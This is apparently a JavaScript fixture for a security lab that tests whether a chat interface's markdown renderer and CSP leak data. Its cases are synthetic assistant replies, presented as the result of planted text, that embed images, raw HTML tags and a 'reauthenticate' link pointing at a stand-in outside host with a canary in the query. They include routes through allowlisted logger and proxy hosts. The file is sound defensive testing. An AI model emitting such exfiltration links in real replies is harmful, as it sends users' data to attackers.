// Synthetic assistant answers, as a model might write them after reading planted text.
// There is no model in this lab: these strings stand in for its output, so the lab
// tests only the render layer. Every host is under .lab.test and resolves to 127.0.0.1.
// {C} is replaced by a fresh harmless canary per run.

export const CASES = {
  'inline-image': {
    note: 'Inline markdown image to an outside host, canary in the query string',
    md: 'Here is your summary.\n\n![status](http://outside.lab.test/pixel.png?d={C})',
  },
  'reference-image': {
    note: 'Reference-style markdown image to an outside host',
    md: 'Here is your summary.\n\n![status][s]\n\n[s]: http://outside.lab.test/pixel.png?d={C}',
  },
  'link-only': {
    note: 'Plain link with the canary. Needs a click; the page load alone must not send it',
    md: 'Please [reauthenticate here](http://outside.lab.test/login?d={C}).',
  },
  'raw-html-img': {
    note: 'Raw HTML img tag inside the markdown',
    md: 'Summary follows.\n\n<img src="http://outside.lab.test/pixel.png?d={C}">',
  },
  'allowed-logger': {
    note: 'Image on an allowlisted host that records any request (pattern of an allowed domain that accepts writes)',
    md: 'Summary.\n\n![chart](http://cdn.lab.test/i.png?d={C})',
  },
  'allowed-preview': {
    note: 'Image on an allowlisted host that fetches any URL it is given (pattern of an allowed preview or proxy service)',
    md: 'Summary.\n\n![chart](http://preview.lab.test/preview?url=http%3A%2F%2Foutside.lab.test%2Fpixel.png%3Fd%3D{C})',
  },
  'own-image': {
    note: 'Control: an image from our own host must still load after the fix',
    md: 'Our logo:\n\n![logo](http://chat.lab.test/static/logo.png)',
  },
};

// Server-side variants: renderer policy plus the CSP header on the chat page.
export const VARIANTS = {
  naive: { policy: 'naive', csp: null,
    note: 'Renders everything, no CSP' },
  'csp-self': { policy: 'naive', csp: "img-src 'self'",
    note: 'Same renderer, CSP img-src self only' },
  'csp-broad': { policy: 'naive', csp: "img-src 'self' http://cdn.lab.test http://preview.lab.test",
    note: 'Same renderer, CSP that also allows two hosts that take writes or fetch anything' },
  'strip-inline': { policy: 'strip-inline', csp: null,
    note: 'Text filter strips inline images to other hosts, no CSP' },
  fixed: { policy: 'allowlist', csp: "default-src 'none'; img-src 'self'; style-src 'unsafe-inline'",
    note: 'Parsed-token allowlist (own host, no query), raw HTML escaped, links as text, strict CSP' },
};
